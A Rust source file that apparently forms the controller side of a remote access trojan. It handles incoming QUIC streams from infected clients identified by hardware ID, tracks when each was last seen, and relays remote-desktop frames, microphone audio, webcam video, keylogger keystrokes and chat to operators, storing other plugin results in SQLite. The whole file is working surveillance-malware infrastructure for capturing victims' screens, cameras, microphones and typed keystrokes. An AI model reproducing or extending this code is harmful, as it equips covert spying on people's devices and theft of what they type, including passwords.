use crate::state::{AppState, RdFrame};
use shared::protocol::response::ClientResponse;
use shared::protocol::command::{
    PLUGIN_REMOTE_DESKTOP, PLUGIN_AUDIO, PLUGIN_WEBCAM,
    PLUGIN_KEYLOGGER, PLUGIN_CHAT, PLUGIN_NETWORK_BENCH,
    ACTION_NET_BENCH_START,
};
use shared::models::remotedesktop::RemoteDesktopResponse;
use shared::models::audio::AudioResponse;

pub fn handle_incoming_stream(
    connection: quinn::Connection,
    state: AppState,
    mut recv: quinn::RecvStream,
    hwid: String,
) {
    let hwid_clone = hwid.clone();
    let registry = state.plugin_registry.clone();
    let db = state.db.clone();
    let frame_relays = state.frame_relays.clone();
    let audio_relays = state.audio_relays.clone();
    let webcam_relays = state.webcam_relays.clone();
    let chat_relays = state.chat_relays.clone();
    let keylogger_relays = state.keylogger_relays.clone();
    let connection_clone = connection.clone();

    tokio::spawn(async move {
        let mut stream_frame_count = 0u64;
        let mut upload_start_time: Option<std::time::Instant> = None;
        let mut upload_bytes_received = 0u64;
        let mut is_upload_stream = false;
        let mut last_db_update = std::time::Instant::now() - std::time::Duration::from_secs(10);

        loop {
            let data = match shared::protocol::framing::read_frame(&mut recv).await {
                Ok(Some(data)) => data,
                Ok(None) => {
                    tracing::debug!("Uni-stream from {} finished cleanly after {} frames", hwid_clone, stream_frame_count);
                    if is_upload_stream && upload_bytes_received > 0 {
                        if let Some(start) = upload_start_time {
                            let duration = start.elapsed();
                            let duration_ms = duration.as_millis().max(1) as u64;
                            let upload_mbps = (upload_bytes_received as f64 * 8.0 / 1_000_000.0) / duration.as_secs_f64().max(0.001);
                            tracing::info!("Upload bench completed for {}: received {} bytes in {}ms ({:.2} Mbps)", hwid_clone, upload_bytes_received, duration_ms, upload_mbps);

                            let bench_resp = shared::models::network_bench::NetworkBenchResponse::UploadFinished {
                                bytes_received: upload_bytes_received,
                                duration_ms,
                                upload_mbps,
                            };
                            if let Ok(payload) = bincode::serialize(&bench_resp) {
                                let pm = shared::protocol::command::PluginMessage {
                                    plugin_id: PLUGIN_NETWORK_BENCH,
                                    action_id: ACTION_NET_BENCH_START,
                                    payload,
                                };
                                if let Ok(encoded) = bincode::serialize(&pm) {
                                    if let Ok(mut send_stream) = connection_clone.open_uni().await {
                                        let _ = shared::protocol::framing::write_frame_finish(&mut send_stream, &encoded).await;
                                    }
                                }
                            }
                        }
                    }
                    break;
                }
                Err(e) => {
                    tracing::error!("Failed to read uni stream from {} after {} frames: {}", hwid_clone, stream_frame_count, e);
                    break;
                }
            };

            stream_frame_count += 1;
            tracing::debug!("Read {}B from uni-stream for {} (stream frame #{})", data.len(), hwid_clone, stream_frame_count);

            // Update in-memory active_clients map immediately
            state.active_clients.insert(hwid_clone.clone(), std::time::Instant::now());

            // Throttle database updates to once every 10 seconds to avoid SQLite write lock overhead
            if last_db_update.elapsed() >= std::time::Duration::from_secs(10) {
                last_db_update = std::time::Instant::now();
                let db_clone = db.clone();
                let hwid_db = hwid_clone.clone();
                tokio::spawn(async move {
                    let _ = sqlx::query("UPDATE clients SET last_seen = CURRENT_TIMESTAMP WHERE hwid = ?")
                        .bind(&hwid_db)
                        .execute(&db_clone)
                        .await;
                });
            }

            if let Ok(response) = bincode::deserialize::<ClientResponse>(&data) {
                let handled = match response.origin_plugin_id {
                    PLUGIN_REMOTE_DESKTOP => {
                        handle_remote_desktop(&response, &frame_relays, &hwid_clone).await
                    }
                    PLUGIN_AUDIO => {
                        handle_audio(&response, &audio_relays, &hwid_clone).await
                    }
                    PLUGIN_WEBCAM => {
                        handle_webcam(&response, &webcam_relays, &hwid_clone).await
                    }
                    PLUGIN_KEYLOGGER => {
                        handle_keylogger(&response, &keylogger_relays, &hwid_clone).await
                    }
                    PLUGIN_CHAT => {
                        handle_chat(&response, &chat_relays, &hwid_clone).await
                    }
                    PLUGIN_NETWORK_BENCH => {
                        // Network bench stays inline: it mutates loop-local state
                        // (upload_bytes_received, is_upload_stream, recv stream)
                        if let Some(ref payload) = response.data {
                             if is_upload_stream {
                                 if let Ok(bench_resp) = bincode::deserialize::<shared::models::network_bench::NetworkBenchResponse>(payload) {
                                     match bench_resp {
                                         shared::models::network_bench::NetworkBenchResponse::UploadChunk { data, .. } => {
                                             upload_bytes_received += data.len() as u64;
                                             if upload_bytes_received % (1024 * 1024) == 0 || stream_frame_count % 5 == 0 {
                                                 tracing::info!("Received UploadChunk! total bytes so far: {}", upload_bytes_received);
                                             }
                                         }
                                         _ => {}
                                     }
                                 } else {
                                     upload_bytes_received += payload.len() as u64;
                                 }
                             } else {
                                 if let Ok(action) = bincode::deserialize::<shared::models::network_bench::NetworkBenchAction>(payload) {
                                     match action {
                                         shared::models::network_bench::NetworkBenchAction::Ping { seq, timestamp_ms } => {
                                             let echo = shared::models::network_bench::NetworkBenchResponse::PingEcho { seq, timestamp_ms };
                                             if let Ok(echo_payload) = bincode::serialize(&echo) {
                                                 let pm = shared::protocol::command::PluginMessage {
                                                     plugin_id: PLUGIN_NETWORK_BENCH,
                                                     action_id: ACTION_NET_BENCH_START,
                                                     payload: echo_payload,
                                                 };
                                                 if let Ok(encoded) = bincode::serialize(&pm) {
                                                     if let Ok(mut send_stream) = connection_clone.open_uni().await {
                                                         let _ = shared::protocol::framing::write_frame_finish(&mut send_stream, &encoded).await;
                                                     }
                                                 }
                                             }
                                         }
                                         shared::models::network_bench::NetworkBenchAction::UploadStart { total_chunks, chunk_size } => {
                                             upload_start_time = Some(std::time::Instant::now());
                                             upload_bytes_received = 0u64;
                                             is_upload_stream = true;
                                             tracing::info!("Upload benchmark starting for {}: {} chunks of {}B", hwid_clone, total_chunks, chunk_size);

                                             let mut buffer = [0u8; 65536];
                                             while let Ok(Some(n)) = recv.read(&mut buffer).await {
                                                 upload_bytes_received += n as u64;
                                             }
                                         }
                                         shared::models::network_bench::NetworkBenchAction::DownloadStart { total_chunks, chunk_size } => {
                                              tracing::info!("Download benchmark starting for {}: {} chunks of {}B (zero-allocation)", hwid_clone, total_chunks, chunk_size);
                                              let connection_inner = connection_clone.clone();
                                              tokio::spawn(async move {
                                                  if let Ok(mut send_stream) = connection_inner.open_uni().await {
                                                      let mut start_header = [0u8; 16];
                                                      start_header[0..4].copy_from_slice(&12u32.to_le_bytes()); 
                                                      start_header[4..6].copy_from_slice(&14u16.to_le_bytes()); 
                                                      start_header[6..8].copy_from_slice(&122u16.to_le_bytes()); 
                                                      start_header[8..16].copy_from_slice(&0u64.to_le_bytes()); 

                                                      if send_stream.write_all(&start_header).await.is_ok() {
                                                           let dummy_chunk = &[0u8; 65536];
                                                           let total_bytes = total_chunks as u64 * chunk_size as u64;
                                                          let mut bytes_sent = 0u64;

                                                          while bytes_sent < total_bytes {
                                                              let to_send = (total_bytes - bytes_sent).min(dummy_chunk.len() as u64) as usize;
                                                              if send_stream.write_all(&dummy_chunk[..to_send]).await.is_err() {
                                                                  break;
                                                              }
                                                              bytes_sent += to_send as u64;
                                                          }
                                                      }
                                                      let _ = send_stream.finish();
                                                  }
                                              });
                                          }
                                         _ => {}
                                     }
                                 } else if let Ok(bench_resp) = bincode::deserialize::<shared::models::network_bench::NetworkBenchResponse>(payload) {
                                     match bench_resp {
                                         shared::models::network_bench::NetworkBenchResponse::ResultSummary { rtt_min_ms: _rtt_min_ms, rtt_max_ms: _rtt_max_ms, rtt_avg_ms, jitter_ms: _jitter_ms, upload_mbps, download_mbps } => {
                                             tracing::info!("Received network bench summary from {}: RTT avg: {:.2}ms, Upload: {:.2} Mbps, Download: {:.2} Mbps",
                                                 hwid_clone, rtt_avg_ms, upload_mbps, download_mbps);

                                             let status_str = "success";
                                             let _ = sqlx::query(
                                                 "INSERT INTO task_results (hwid, plugin_id, status, message, data) VALUES (?, ?, ?, ?, ?)"
                                             )
                                             .bind(&hwid_clone)
                                             .bind(PLUGIN_NETWORK_BENCH as i32)
                                             .bind(status_str)
                                             .bind(&Some(format!("RTT: {:.2}ms | Upload: {:.2} Mbps | Download: {:.2} Mbps", rtt_avg_ms, upload_mbps, download_mbps)))
                                             .bind(payload)
                                             .execute(&db)
                                             .await;
                                         }
                                         _ => {}
                                     }
                                 } else {
                                     tracing::warn!("Failed to deserialize plugin 14 payload as Action or Response! Payload size: {}B", payload.len());
                                 }
                             }
                         }
                         true // handled — always continue
                    }
                    _ => false, // not a streaming plugin — fall through to DB storage
                };

                if handled {
                    continue;
                }

                // ── Default: store response in DB ──
                let status_str = match response.status {
                    shared::protocol::response::ResponseStatus::Success => "success",
                    shared::protocol::response::ResponseStatus::Error => "error",
                };

                let _ = sqlx::query(
                    "INSERT INTO task_results (hwid, plugin_id, status, message, data) VALUES (?, ?, ?, ?, ?)"
                )
                .bind(&hwid_clone)
                .bind(i32::from(response.origin_plugin_id))
                .bind(status_str)
                .bind(&response.message)
                .bind(response.data.as_deref())
                .execute(&db)
                .await;

                if let Some(ref payload) = response.data {
                    if let Err(e) = registry.route_packet(&hwid_clone, response.origin_plugin_id, 0, payload).await {
                        tracing::error!("Failed to route packet for plugin {}: {}", response.origin_plugin_id, e);
                    }
                }
            } else {
                tracing::error!("Failed to parse ClientResponse from uni stream for {} ({}B data)", hwid_clone, data.len());
            }
        }
    });
}

// ─── Extracted plugin handlers ─────────────────────────────────────────────

/// Returns true if the response was fully handled (caller should `continue`).
async fn handle_remote_desktop(
    response: &ClientResponse,
    frame_relays: &dashmap::DashMap<String, tokio::sync::broadcast::Sender<RdFrame>>,
    hwid: &str,
) -> bool {
    let Some(ref payload) = response.data else {
        tracing::warn!("RD response from {} has no data payload", hwid);
        return false;
    };

    if payload.len() >= 22 && payload[0] == 1 {
        let is_gdi = (payload[1] & 2) != 0;
        let is_keyframe = (payload[1] & 1) == 1;
        let timestamp_ms = u64::from_le_bytes(payload[2..10].try_into().unwrap());
        let sequence = u64::from_le_bytes(payload[10..18].try_into().unwrap());
        let width = u16::from_le_bytes(payload[18..20].try_into().unwrap());
        let height = u16::from_le_bytes(payload[20..22].try_into().unwrap());
        let nal_data = &payload[22..];

        if let Some(tx) = frame_relays.get(hwid) {
            let subscribers = tx.receiver_count();
            let mut wire_data = bytes::BytesMut::with_capacity(1 + 8 + nal_data.len());
            let wire_type = u8::from(is_keyframe) | (if is_gdi { 2 } else { 0 });
            wire_data.extend_from_slice(&[wire_type]);
            wire_data.extend_from_slice(&timestamp_ms.to_le_bytes());
            wire_data.extend_from_slice(nal_data);

            let result = tx.send(RdFrame {
                is_keyframe,
                timestamp_ms,
                width,
                height,
                wire_data: wire_data.freeze(),
            });

            if sequence % 30 == 0 || sequence < 5 {
                tracing::debug!(
                    "Frame #{} relayed for {} (keyframe={}, {}B NAL, {}x{}, subscribers={}{})",
                    sequence, hwid, is_keyframe, nal_data.len(), width, height, subscribers,
                    if result.is_err() { ", SEND_FAILED (no subscribers)" } else { "" }
                );
            }
        } else {
            tracing::debug!("No frame relay channel for {} (frame #{})", hwid, sequence);
        }
        true
    } else if let Ok(rd_resp) = bincode::deserialize::<RemoteDesktopResponse>(payload) {
        tracing::info!("RD non-frame response from {}: {:?}", hwid, rd_resp);
        false // let it fall through to DB
    } else {
        tracing::warn!("Failed to deserialize RD response from {} ({}B payload)", hwid, payload.len());
        false
    }
}

async fn handle_audio(
    response: &ClientResponse,
    audio_relays: &dashmap::DashMap<String, tokio::sync::broadcast::Sender<Vec<u8>>>,
    hwid: &str,
) -> bool {
    let Some(ref payload) = response.data else { return false };
    if let Ok(audio_resp) = bincode::deserialize::<AudioResponse>(payload) {
        match audio_resp {
            AudioResponse::AudioData { data } => {
                if let Some(tx) = audio_relays.get(hwid) {
                    let _ = tx.send(data);
                }
                true
            }
            _ => {
                tracing::info!("Audio non-data response from {}: {:?}", hwid, audio_resp);
                false
            }
        }
    } else {
        false
    }
}

async fn handle_webcam(
    response: &ClientResponse,
    webcam_relays: &dashmap::DashMap<String, tokio::sync::broadcast::Sender<RdFrame>>,
    hwid: &str,
) -> bool {
    let Some(ref payload) = response.data else { return false };
    if let Ok(shared::models::webcam::WebcamResponse::Frame { nal_data, is_keyframe, timestamp_ms, sequence: _, width, height }) = bincode::deserialize::<shared::models::webcam::WebcamResponse>(payload) {
        if let Some(tx) = webcam_relays.get(hwid) {
            let mut wire_data = bytes::BytesMut::with_capacity(1 + 8 + nal_data.len());
            wire_data.extend_from_slice(&[u8::from(is_keyframe)]);
            wire_data.extend_from_slice(&timestamp_ms.to_le_bytes());
            wire_data.extend_from_slice(&nal_data);
            let _ = tx.send(RdFrame {
                is_keyframe,
                timestamp_ms,
                width,
                height,
                wire_data: wire_data.freeze(),
            });
        }
        true
    } else {
        false
    }
}

async fn handle_keylogger(
    response: &ClientResponse,
    keylogger_relays: &dashmap::DashMap<String, tokio::sync::broadcast::Sender<String>>,
    hwid: &str,
) -> bool {
    let Some(ref payload) = response.data else { return false };
    if let Ok(keylogger_resp) = bincode::deserialize::<shared::models::keylogger::KeyloggerResponse>(payload) {
        match keylogger_resp {
            shared::models::keylogger::KeyloggerResponse::Keystrokes { buffer } => {
                if let Some(tx) = keylogger_relays.get(hwid) {
                    let _ = tx.send(buffer);
                }
                true
            }
            _ => false, // OfflineLogsFetched etc → fall through to DB
        }
    } else {
        false
    }
}

async fn handle_chat(
    response: &ClientResponse,
    chat_relays: &dashmap::DashMap<String, tokio::sync::broadcast::Sender<shared::models::chat::ChatMessage>>,
    hwid: &str,
) -> bool {
    let Some(ref payload) = response.data else { return false };
    if let Ok(shared::models::chat::ChatAction::Message(chat_msg)) = bincode::deserialize::<shared::models::chat::ChatAction>(payload) {
        if let Some(tx) = chat_relays.get(hwid) {
            let _ = tx.send(chat_msg);
        }
        true
    } else {
        false
    }
}
